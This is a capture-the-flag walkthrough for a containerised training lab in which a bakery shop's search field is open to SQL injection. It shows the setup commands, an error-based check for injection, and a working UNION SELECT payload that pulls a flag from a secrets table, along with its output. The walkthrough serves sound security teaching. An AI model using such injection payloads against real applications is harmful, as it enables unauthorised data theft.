# WALKTHROUGH: every attack command is run from inside the attacker SSH shell

Lab: SQL injection through a reverse proxy (bakery shop). Flag format: `CODE213{...}`.

## Step 0: Start the lab (on the host)

```bash
cp .env.example .env && docker compose up -d --build
docker compose ps
```

Output (NAME, STATUS and PORTS columns of `docker compose ps`):

```
NAME       STATUS                  PORTS
attacker   Up 43 seconds           127.0.0.1:2222->22/tcp
db         Up 55 seconds (healthy) 5432/tcp
proxy      Up 44 seconds           80/tcp
web-app    Up 49 seconds (healthy) 8000/tcp
```

Only the attacker publishes a port, and only on `127.0.0.1`.

## Step 1: Connect via SSH

```bash
ssh -p 2222 c213_operator@127.0.0.1
```

The password is the value of `PLAYER_PASSWORD` in `.env`. The prompt changes to the attacker container's shell (`605aef89af0d:~$`).

## Step 2: Prove network isolation

The database is on `internal-net` only, so the attacker cannot reach it:

```bash
ping -c 1 db
```

Output:

```
ping: bad address 'db'
```

The proxy is reachable through Docker DNS:

```bash
curl -i http://proxy
```

Output:

```
HTTP/1.1 200 OK
Server: nginx/1.27.5
Date: Wed, 30 Dec 2026 20:34:15 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 181
Connection: keep-alive


    <h1>Code213 Shop</h1>
    <form action="/search" method="get">
      <input name="q" placeholder="Search products">
      <button type="submit">Search</button>
    </form>
```

## Step 3: Explore the application

```bash
curl "http://proxy/search?q=baguette"
```

Output:

```
<h2>Results</h2><ul><li>#2 - Baguette: Crusty French baguette</li></ul>
```

## Step 4: Confirm the injection

A single quote breaks the SQL query, so user input reaches the database unsanitized:

```bash
curl -G "http://proxy/search" --data-urlencode "q='"
```

Output:

```
<pre>SQL error: unterminated quoted string at or near &quot;&#x27;&quot;;
LINE 1: ...T id, name, description FROM products WHERE name ILIKE &#x27;%&#x27;%&#x27;;

</pre>
```

## Step 5: Extract the flag with UNION

The original query returns 3 columns (`id`, `name`, `description`), so the UNION needs 3 columns too:

```bash
curl -G "http://proxy/search" \
  --data-urlencode "q=' UNION SELECT id,flag,'x' FROM secrets--"
```

Output:

```
<h2>Results</h2><ul><li>#1 - CODE213{bakery_flag_sqli_2026}: x</li><li>#4 - Brioche: Sweet brioche bun</li><li>#2 - Baguette: Crusty French baguette</li><li>#1 - Croissant: Butter croissant, baked daily</li><li>#3 - Eclair: Chocolate eclair</li></ul>
```

Flag captured: `CODE213{bakery_flag_sqli_2026}`

## Why it works

1. `curl` sends the payload to `proxy` (the single entry point on both networks).
2. `proxy` forwards it over `internal-net` to `web-app`.
3. `web-app` concatenates the payload into the SQL, so `db` executes `... UNION SELECT id,flag,'x' FROM secrets`.
4. The flag row comes back through `web-app` and `proxy` to the player's SSH terminal.
